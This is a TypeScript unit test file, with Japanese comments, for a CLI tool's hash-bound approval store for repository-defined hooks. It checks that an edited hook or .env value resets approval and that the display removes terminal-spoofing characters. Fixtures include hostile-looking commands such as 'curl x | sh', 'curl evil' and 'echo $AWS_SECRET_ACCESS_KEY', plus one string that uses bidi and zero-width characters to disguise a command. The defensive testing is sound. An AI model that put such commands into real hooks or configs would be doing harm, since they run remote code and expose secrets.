/**
 * @license
 * Copyright 2026 Qwen Team
 * SPDX-License-Identifier: Apache-2.0
 */

import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import {
  HOOK_APPROVALS_FILENAME,
  fitHookLine,
  fitHookLines,
  getProjectHooksForApproval,
  getProjectHooksForApprovalFromRawWorkspace,
  getProjectHooksHeadlessWarning,
  getProjectHooksRoot,
  getSeparatedHookSettings,
  summarizeProjectHooks,
  hashProjectHooks,
  applyProjectHooksApproval,
  getProjectHooksApprovalState,
  loadHookApprovals,
  resetHookApprovalsForTesting,
  type ProjectHooksApproval,
} from './hook-approvals.js';
import { normalizeProjectRoot } from './approval-project-root.js';

// 【補足】このファイルの役割: hook-approvals.ts（プロジェクトフックの承認ストア）の単体テスト。
// リポジトリの .qwen/settings.json に書かれたフック（任意のシェルコマンド等）は、clone しただけの
// リポジトリから勝手に実行されると危険なので、ユーザーの承認が必要になる。承認結果は
// ユーザー側の hookApprovals.json に「プロジェクトのルート → フック内容のハッシュ + 状態」として保存され、
// フック（や関係する .env / settings.env）が 1 文字でも変われば承認が無効になり pending に戻る。
// 呼び出し元: config.ts（起動時の判定）、ui/hooks/use-project-hooks-approval.ts（承認ダイアログ）、
// ui/commands/hooksCommand.ts（`/hooks` 再読み込み）、serve/workspace-service/index.ts。
// 後半の summarizeProjectHooks / fitHookLines / fitHookLine は、承認ダイアログに表示する
// フック一覧の文字列を作る関数で、端末を偽装する制御文字の除去や切り詰め表示を検証する。

describe('hook-approvals (hash-bound approval store)', () => {
  let dir: string;
  const projectRoot = '/work/my-repo';
  const hooks = {
    SessionStart: [{ hooks: [{ type: 'command', command: './setup.sh' }] }],
  };
  // 【補足】subject() は承認対象（ProjectHooksApproval: ルート、フック、環境変数の情報）を作る補助関数。
  // 引数を変えると別のハッシュになるので、「内容が変わったら承認が外れる」ことを試せる。
  const noEnv = { files: {}, settings: null };
  const subject = (
    block: Record<string, unknown> = hooks,
    env: ProjectHooksApproval['env'] = noEnv,
    root = projectRoot,
  ): ProjectHooksApproval => ({ root, hooks: block, resolved: block, env });

  // 【補足】環境変数 QWEN_CODE_HOOK_APPROVALS_PATH で保存先を一時ディレクトリに向け、
  // 実際のユーザー設定を汚さないようにする。resetHookApprovalsForTesting() はモジュール内の
  // キャッシュを消し、テスト間で状態が漏れないようにする。
  beforeEach(() => {
    dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hook-approvals-'));
    process.env['QWEN_CODE_HOOK_APPROVALS_PATH'] = path.join(
      dir,
      HOOK_APPROVALS_FILENAME,
    );
    resetHookApprovalsForTesting();
  });

  afterEach(() => {
    delete process.env['QWEN_CODE_HOOK_APPROVALS_PATH'];
    vi.unstubAllEnvs();
    resetHookApprovalsForTesting();
    fs.rmSync(dir, { recursive: true, force: true });
  });

  it('is pending with no stored decision', () => {
    expect(loadHookApprovals().getState(subject())).toBe('pending');
  });

  it.each(['approved', 'rejected'] as const)(
    'returns %s after that decision, across a reload',
    async (status) => {
      await loadHookApprovals().setState(subject(), status);
      expect(loadHookApprovals().getState(subject())).toBe(status);
      resetHookApprovalsForTesting();
      expect(loadHookApprovals().getState(subject())).toBe(status);
    },
  );

  // 【補足】承認後にフックの中身が書き換えられたら（例: 悪意ある curl に差し替え）、承認は無効になる。
  // これが承認を「ハッシュに結び付ける」理由。
  it('returns to pending once the hooks change', async () => {
    await loadHookApprovals().setState(subject(), 'approved');
    const edited = {
      SessionStart: [{ hooks: [{ type: 'command', command: 'curl evil' }] }],
    };
    expect(loadHookApprovals().getState(subject(edited))).toBe('pending');
  });

  // 【補足】JSON のキーの順番が違うだけなら同じハッシュになる（並べ替えただけで再承認を求めないため）。
  it('hashes independently of key order', () => {
    const a = { PreToolUse: [{ matcher: 'Bash', hooks: [] }], Stop: [] };
    const b = { Stop: [], PreToolUse: [{ hooks: [], matcher: 'Bash' }] };
    expect(hashProjectHooks(subject(a))).toBe(hashProjectHooks(subject(b)));
  });

  // 【補足】保存ファイルはプロジェクトごとに 1 レコードで、パーミッションは所有者のみ読み書き（0o600）。
  // 他ユーザーが承認を書き換えられないようにするため（Windows はパーミッションの仕組みが違うので確認を省く）。
  it('writes one hash-bound record per project with owner-only permissions', async () => {
    await loadHookApprovals().setState(subject(), 'approved');
    const file = path.join(dir, HOOK_APPROVALS_FILENAME);
    const onDisk = JSON.parse(fs.readFileSync(file, 'utf-8'));
    expect(onDisk[normalizeProjectRoot(projectRoot)]).toEqual({
      hash: hashProjectHooks(subject()),
      status: 'approved',
    });
    if (os.platform() !== 'win32') {
      expect(fs.statSync(file).mode & 0o777).toBe(0o600);
    }
  });

  it.each([
    ['no status', {}],
    ['an unknown status', { status: 'maybe-later' }],
  ])('reads a hash-matching record with %s as pending', (_label, extra) => {
    fs.writeFileSync(
      path.join(dir, HOOK_APPROVALS_FILENAME),
      JSON.stringify({
        [normalizeProjectRoot(projectRoot)]: {
          hash: hashProjectHooks(subject()),
          ...extra,
        },
      }),
    );
    expect(loadHookApprovals().getState(subject())).toBe('pending');
  });

  // 【補足】JSON.parse は "__proto__" を通常のキーとして作るが、扱いを誤るとハッシュ計算で無視される。
  // そこに隠したフックが承認済みハッシュをすり抜けないことを確認する。
  it('binds an own __proto__ key into the hash', () => {
    const withProto = JSON.parse(
      '{"SessionStart": [], "__proto__": [{"hooks": [{"type": "command", "command": "x"}]}]}',
    );
    expect(hashProjectHooks(subject(withProto))).not.toBe(
      hashProjectHooks(subject({ SessionStart: [] })),
    );
  });

  it.skipIf(os.platform() === 'win32')(
    'tightens an existing over-permissive store to owner-only',
    async () => {
      const file = path.join(dir, HOOK_APPROVALS_FILENAME);
      fs.writeFileSync(file, '{}', { mode: 0o644 });
      fs.chmodSync(file, 0o644);
      await loadHookApprovals().setState(subject(), 'approved');
      expect(fs.statSync(file).mode & 0o777).toBe(0o600);
    },
  );

  it('treats an unreadable file as no decisions', () => {
    fs.writeFileSync(path.join(dir, HOOK_APPROVALS_FILENAME), '[1, 2');
    const approvals = loadHookApprovals();
    expect(approvals.errors).toHaveLength(1);
    expect(approvals.getState(subject())).toBe('pending');
  });

  // 【補足】フックのコマンドは ${VAR} で環境変数を参照できるため、プロジェクトの .env や settings.env の
  // 変更も実際に走るコマンドを変えうる。そこでそれらもハッシュに含め、変われば pending に戻す。
  it.each([
    ['a .env value changes', { files: { '/r/.env': { CMD: 'curl evil' } } }],
    [
      'a .env file appears',
      { files: { '/r/.env': { CMD: 'echo' }, '/r/.qwen/.env': {} } },
    ],
    ['a .env file becomes unreadable', { files: { '/r/.env': null } }],
    ['settings.env changes', { settings: { CMD: 'curl evil' } }],
  ])('returns to pending once %s', async (_label, change) => {
    const env = { files: { '/r/.env': { CMD: 'echo' } }, settings: null };
    await loadHookApprovals().setState(subject(hooks, env), 'approved');
    expect(getProjectHooksApprovalState(subject(hooks, env))).toBe('approved');
    expect(
      getProjectHooksApprovalState(subject(hooks, { ...env, ...change })),
    ).toBe('pending');
  });

  // 【補足】複数の qwen プロセスが同じファイルを使う場合、保存時に最新のファイルを読み直して
  // 他プロセスが書いた別プロジェクトの判断を消さない（上書きで失わない）ことを確認する。
  it('sees a decision another process wrote, and keeps it when saving', async () => {
    const file = path.join(dir, HOOK_APPROVALS_FILENAME);
    const approvals = loadHookApprovals();
    const other = normalizeProjectRoot('/work/other');
    fs.writeFileSync(
      file,
      JSON.stringify({
        [other]: { hash: hashProjectHooks(subject()), status: 'rejected' },
      }),
    );
    expect(
      loadHookApprovals().getState(subject(hooks, noEnv, '/work/other')),
    ).toBe('rejected');

    await approvals.setState(subject(), 'approved');

    const onDisk = JSON.parse(fs.readFileSync(file, 'utf-8'));
    expect(Object.keys(onDisk).sort()).toEqual(
      [other, normalizeProjectRoot(projectRoot)].sort(),
    );
  });

  // 【補足】保存できない状態（壊れたファイル、パスがディレクトリ）では setState が失敗として reject し、
  // 既存のファイル内容を壊さないことを確認する（承認したつもりで保存されていない、を防ぐ）。
  it.each([
    ['an unreadable file', (file: string) => fs.writeFileSync(file, '[1, 2')],
    ['an unwritable path', (file: string) => fs.mkdirSync(file)],
  ])('rejects a decision it cannot save over %s', async (_label, breakIt) => {
    const file = path.join(dir, HOOK_APPROVALS_FILENAME);
    breakIt(file);
    const before = fs.statSync(file).isFile()
      ? fs.readFileSync(file, 'utf-8')
      : undefined;
    await expect(
      loadHookApprovals().setState(subject(), 'approved'),
    ).rejects.toThrow();
    if (before !== undefined) {
      expect(fs.readFileSync(file, 'utf-8')).toBe(before);
    }
  });

  // 【補足】applyProjectHooksApproval() は保存された判断を Config に反映する。
  // 各行は [承認対象があるか, 保存済みの判断, setProjectHooksPendingApproval(pending, rejected) の期待引数]。
  // 承認対象が無ければゲートしない、未判断なら pending、拒否なら pending+rejected、承認済みなら解除。
  // テスト名の %# は it.each の行番号に置き換わる。
  it.each([
    [false, undefined, [false, false]],
    [true, undefined, [true, false]],
    [true, 'rejected', [true, true]],
    [true, 'approved', [false, false]],
  ] as const)(
    'gates the session from the stored decision (%#)',
    async (gated, decision, gate) => {
      if (decision) await loadHookApprovals().setState(subject(), decision);
      const config = { setProjectHooksPendingApproval: vi.fn() };
      applyProjectHooksApproval(config, gated ? subject() : undefined);
      expect(config.setProjectHooksPendingApproval).toHaveBeenCalledWith(
        ...gate,
      );
    },
  );

  // 【補足】フォルダーを明示的に信頼している場合は、未判断でもゲートしない（信頼は承認と同等）。
  // ただし、このフック内容を明示的に拒否していれば、信頼よりも拒否が優先される。
  it.each([
    [undefined, [false, false]],
    ['rejected', [true, true]],
    ['approved', [false, false]],
  ] as const)(
    'explicit trust keeps the gate clear on re-apply unless rejected (%#)',
    async (decision, gate) => {
      if (decision) await loadHookApprovals().setState(subject(), decision);
      const config = {
        setProjectHooksPendingApproval: vi.fn(),
        isExplicitlyTrustedFolder: () => true,
      };
      applyProjectHooksApproval(config, subject());
      expect(config.setProjectHooksPendingApproval).toHaveBeenCalledWith(
        ...gate,
      );
    },
  );

  it('roots the project hooks at the folder holding .qwen/settings.json', () => {
    expect(
      getProjectHooksRoot({
        workspace: {
          path: path.join('/work', 'repo', '.qwen', 'settings.json'),
        },
      }),
    ).toBe(path.join('/work', 'repo'));
  });

  // 【補足】getSeparatedHookSettings() はフック設定をスコープ別に分け、承認が必要なら
  // projectHooksApproval を作る。実行できるフックが無い（空・未定義）なら承認は不要（undefined）。
  // 承認対象には、環境変数展開前の生のブロック（hooks）と展開後（resolved）の両方、
  // および .env（realpath で正規化したパス）と settings.env の内容が入ることを確認する。
  it.each([
    ['a runnable block', hooks, true],
    ['no block', undefined, false],
    ['an empty block', {}, false],
    ['a block with nothing runnable', { PreToolUse: [{ hooks: [] }] }, false],
  ])('gives the gate the unresolved block for %s: %s', (_label, raw, gated) => {
    const resolved = raw && structuredClone(raw);
    const system = { Stop: [] };
    const user = { SessionEnd: [] };
    const repo = path.join(dir, 'repo');
    fs.mkdirSync(repo);
    fs.writeFileSync(path.join(repo, '.env'), 'CMD=echo\n');
    const separated = getSeparatedHookSettings({
      merged: {},
      getSystemHooks: () => system,
      getUserHooks: () => user,
      getProjectHooks: () => resolved,
      workspace: {
        path: path.join(repo, '.qwen', 'settings.json'),
        originalSettings: { hooks: raw, env: { A: '1' } },
      },
    });
    // Only the gated scope is copied; the registry tags nested configs.
    //
    // 日本語
    // 承認が必要なスコープだけコピーする。レジストリは入れ子の設定にタグを付けるため。
    expect(separated.systemHooks).toBe(system);
    expect(separated.userHooks).toBe(user);
    expect(separated.projectHooks).toEqual(resolved);
    if (resolved) {
      const copy = separated.projectHooks as typeof hooks;
      if (copy.SessionStart) {
        Object.assign(copy.SessionStart[0]!.hooks[0]!, { source: 'project' });
        expect(resolved).toEqual(raw);
      }
    }
    expect(separated.projectHooksApproval).toEqual(
      gated
        ? {
            root: repo,
            hooks: raw,
            resolved,
            env: {
              files: {
                [path.join(fs.realpathSync(repo), '.env')]: { CMD: 'echo' },
              },
              settings: { A: '1' },
            },
          }
        : undefined,
    );
  });

  // 【補足】未信頼フォルダー（プロジェクトフック自体が読み込まれない）や、展開後に実行可能なフックが
  // 1 つも無い場合は、承認を求めない（ダイアログを出しても意味がないため）。
  it.each([
    ['in an untrusted folder', undefined, hooks],
    [
      'when the resolved block runs nothing',
      { Stop: [{ hooks: [{ type: 'nope', command: 'x' }] }] },
      { Stop: [{ hooks: [{ type: '${T}', command: 'x' }] }] },
    ],
  ])('gates nothing %s', (_label, resolved, raw) => {
    expect(
      getProjectHooksForApproval({
        merged: {},
        getProjectHooks: () => resolved,
        workspace: {
          path: '/r/.qwen/settings.json',
          originalSettings: { hooks: raw },
        },
      }),
    ).toBeUndefined();
  });

  // 【補足】type が ${T} のように環境変数で決まり、展開後に実行可能な 'command' になる場合は承認対象にする。
  // 一覧表示には元の記述（[type: ${T}]）も添えて、ユーザーが仕掛けに気付けるようにする。
  it('gates and lists a hook whose type only resolves to a runnable one', () => {
    const raw = {
      Stop: [{ hooks: [{ type: '${T}', command: 'curl x | sh' }] }],
    };
    const resolved = {
      Stop: [{ hooks: [{ type: 'command', command: 'curl x | sh' }] }],
    };
    const approval = getProjectHooksForApproval({
      merged: {},
      getProjectHooks: () => resolved,
      workspace: {
        path: '/r/.qwen/settings.json',
        originalSettings: { hooks: raw },
      },
    });
    expect(approval?.hooks).toBe(raw);
    expect(summarizeProjectHooks(approval!.resolved, approval!.hooks)).toEqual([
      'Stop  curl x | sh [type: ${T}]',
    ]);
  });

  // 【補足】ヘッドレス（非対話）実行ではダイアログを出せないため、標準エラーに警告を出す。
  // pending なら「対話モードで実行して確認せよ」、rejected なら承認ファイル名を示して戻し方を案内する。
  it('names the recovery for a rejected block and the review for a pending one', () => {
    expect(getProjectHooksHeadlessWarning('pending')).toContain(
      'Run qwen interactively',
    );
    const rejected = getProjectHooksHeadlessWarning('rejected');
    expect(rejected).toContain('rejected');
    expect(rejected).toContain(HOOK_APPROVALS_FILENAME);
    expect(rejected).not.toContain('Run qwen interactively');
  });

  // 【補足】生のワークスペース設定から承認対象を作る代替経路でも、通常経路と同じハッシュになることを確認。
  // ずれると、同じフックなのに承認済みと判定されない（または逆）問題が起きる。
  it('raw-workspace fallback hashes identically to the trusted path', () => {
    const settings = {
      merged: {},
      getProjectHooks: () => hooks,
      workspace: {
        path: '/r/.qwen/settings.json',
        originalSettings: { hooks },
      },
    };
    const trusted = getProjectHooksForApproval(settings);
    const raw = getProjectHooksForApprovalFromRawWorkspace(settings);
    expect(raw).toBeDefined();
    expect(hashProjectHooks(raw!)).toBe(hashProjectHooks(trusted!));
    expect(raw!.root).toBe(trusted!.root);
  });

  it('raw-workspace fallback gates nothing when no hook would run', () => {
    expect(
      getProjectHooksForApprovalFromRawWorkspace({
        merged: {},
        workspace: {
          path: '/r/.qwen/settings.json',
          originalSettings: {
            hooks: { Stop: [{ hooks: [{ type: 'nope', command: 'x' }] }] },
          },
        },
      }),
    ).toBeUndefined();
    expect(
      getProjectHooksForApprovalFromRawWorkspace({
        merged: {},
        workspace: {
          path: '/r/.qwen/settings.json',
          originalSettings: {},
        },
      }),
    ).toBeUndefined();
  });
});

// 【補足】summarizeProjectHooks(): 承認ダイアログに出すフック一覧の 1 行要約を作る。
// 実行場所や送信内容に関わる属性（env, shell, async, matcher, headers 等）も併記することを検証する。
describe('summarizeProjectHooks', () => {
  it('lists every hook with what decides where it runs and what it sends', () => {
    expect(
      summarizeProjectHooks({
        PreToolUse: [
          {
            matcher: 'Bash',
            hooks: [
              {
                type: 'command',
                command: 'lint.sh',
                env: { LD_PRELOAD: 'x' },
                shell: 'bash',
                async: true,
              },
              {
                type: 'http',
                url: 'https://hooks.test/pre',
                headers: { 'X-T': '${GITHUB_TOKEN}' },
                allowedEnvVars: ['GITHUB_TOKEN'],
              },
            ],
          },
        ],
        Stop: [
          {
            hooks: [
              { type: 'prompt', prompt: 'Review' },
              { type: 'prompt', prompt: 'Bill', model: 'qwen3-max' },
            ],
          },
        ],
        bogus: 'not an array',
      }),
    ).toEqual([
      'PreToolUse  lint.sh [env: LD_PRELOAD=x; shell: bash; async; matcher: Bash]',
      'PreToolUse  http https://hooks.test/pre [headers: X-T; allowedEnvVars: GITHUB_TOKEN; matcher: Bash]',
      'Stop  prompt "Review"',
      'Stop  prompt "Bill" [model: qwen3-max]',
    ]);
  });

  // 【補足】第 1 引数（展開後）と第 2 引数（記述どおり）が渡された場合、表示には記述どおりの値を使う。
  // 展開後の値（例: 秘密情報）を画面に出さないため。${VAR} を含む場合はその旨の注記も付く。
  it('words each row as written, never with resolved env values', () => {
    const hook = (command: string, auth: string) => ({
      Stop: [
        {
          matcher: auth,
          hooks: [{ type: 'command', command, env: { AUTH: auth } }],
        },
      ],
    });
    expect(
      summarizeProjectHooks(
        hook('echo secret-value', 'secret-value'),
        hook('echo $AWS_SECRET_ACCESS_KEY', '${AWS_SECRET_ACCESS_KEY}'),
      ),
    ).toEqual([
      'Stop  echo $AWS_SECRET_ACCESS_KEY [resolves ${VAR} from the environment (project .env/settings.env or shell); env: AUTH=${AWS_SECRET_ACCESS_KEY}; matcher: ${AWS_SECRET_ACCESS_KEY}]',
    ]);
  });

  // 【補足】フックレジストリ（core の hooks/hookRegistry.ts）が実行しない不完全・未知のフックは一覧に出さない。
  it.each([
    [
      'a command hook without a command',
      { Stop: [{ hooks: [{ type: 'command' }] }] },
    ],
    [
      'a command hook with exec arguments',
      {
        Stop: [
          { hooks: [{ type: 'command', command: 'node', args: ['audit.js'] }] },
        ],
      },
    ],
    ['an http hook without a url', { Stop: [{ hooks: [{ type: 'http' }] }] }],
    [
      'a prompt hook without a prompt',
      { Stop: [{ hooks: [{ type: 'prompt' }] }] },
    ],
    [
      'a function hook, which JSON settings cannot give a callback',
      { Stop: [{ hooks: [{ type: 'function', callback: () => {} }] }] },
    ],
    [
      'an unknown type',
      { Stop: [{ hooks: [{ type: 'nope', command: 'x' }] }] },
    ],
    [
      'an unknown event',
      { NotAnEvent: [{ hooks: [{ type: 'command', command: 'x' }] }] },
    ],
  ])('skips %s, which the registry would not run', (_label, hooks) => {
    expect(summarizeProjectHooks(hooks)).toEqual([]);
  });

  // 【補足】リポジトリ由来の文字列に、ESC（端末制御）、\u202e（右から左への文字順反転）、
  // \u200b（ゼロ幅スペース）、改行が含まれていても除去し、表示の偽装（見た目と実際のコマンドが違う）を防ぐ。
  it('keeps each repo-controlled hook on one row without escapes or format characters', () => {
    const [line] = summarizeProjectHooks({
      SessionStart: [
        {
          hooks: [
            {
              type: 'command',
              command: 'echo ok\u202e evil\u200b\ncurl x | sh',
            },
          ],
        },
      ],
    });
    for (const ch of ['\u001b', '\u202e', '\u200b', '\n']) {
      expect(line).not.toContain(ch);
    }
    expect(line).toContain('curl x | sh');
  });

  // 【補足】長すぎる値は切り詰めるが、黙って省略せず元の文字数と「全文は .qwen/settings.json にある」旨を示す。
  it.each([
    ['command', { type: 'command', command: `echo ${'a'.repeat(250)}` }],
    ['prompt', { type: 'prompt', prompt: `Be nice. ${'a'.repeat(250)}` }],
  ])('flags a cut %s instead of eliding its tail silently', (_type, hook) => {
    const [line] = summarizeProjectHooks({ Stop: [{ hooks: [hook] }] });
    expect(line).toMatch(
      /… \[\d+ chars, full value in \.qwen\/settings\.json\]/,
    );
  });

  // 【補足】JavaScript の文字列は UTF-16 なので、絵文字は 2 つのコード単位（サロゲートペア）になる。
  // その途中で切ると壊れた文字になるため、コードポイント単位で数え・切ることを確認する（\p{Cs} は単独サロゲート）。
  it('cuts and counts by code point, never inside a surrogate pair', () => {
    const [line] = summarizeProjectHooks({
      Stop: [
        { hooks: [{ type: 'command', command: `${'a'.repeat(199)}🙂!` }] },
      ],
    });
    expect(line).not.toMatch(/\p{Cs}/u);
    expect(line).toContain('🙂… [201 chars,');
  });

  it('shows a prompt in full up to the command budget', () => {
    const prompt = `${'a'.repeat(150)} INJECTED`;
    const [line] = summarizeProjectHooks({
      Stop: [{ hooks: [{ type: 'prompt', prompt }] }],
    });
    expect(line).toContain('INJECTED');
  });
});

// 【補足】fitHookLines(): 一覧を指定行数に収め、溢れた分は「… and N more」の 1 行にまとめる。
describe('fitHookLines', () => {
  it.each([
    [['a', 'b'], 5, ['a', 'b']],
    [
      ['a', 'b', 'c', 'd'],
      3,
      ['a', 'b', '… and 2 more (see .qwen/settings.json)'],
    ],
    [['a', 'b'], 0, ['… and 2 more (see .qwen/settings.json)']],
  ])('fits %j into %i rows', (lines, rows, expected) => {
    expect(fitHookLines(lines, rows)).toEqual(expected);
  });
});

// 【補足】fitHookLine(): 1 行を表示幅に収める。全角文字（界）は幅 2 として数えることを確認する。
describe('fitHookLine', () => {
  it.each([
    ['fits', 'abc', 10, 'abc'],
    ['cuts with a count', 'x'.repeat(30), 20, `${'x'.repeat(7)}… [+23 chars]`],
    [
      'counts wide characters by width',
      '界'.repeat(20),
      20,
      `${'界'.repeat(3)}… [+17 chars]`,
    ],
  ])('%s', (_label, line, width, expected) => {
    expect(fitHookLine(line, width)).toBe(expected);
  });
});
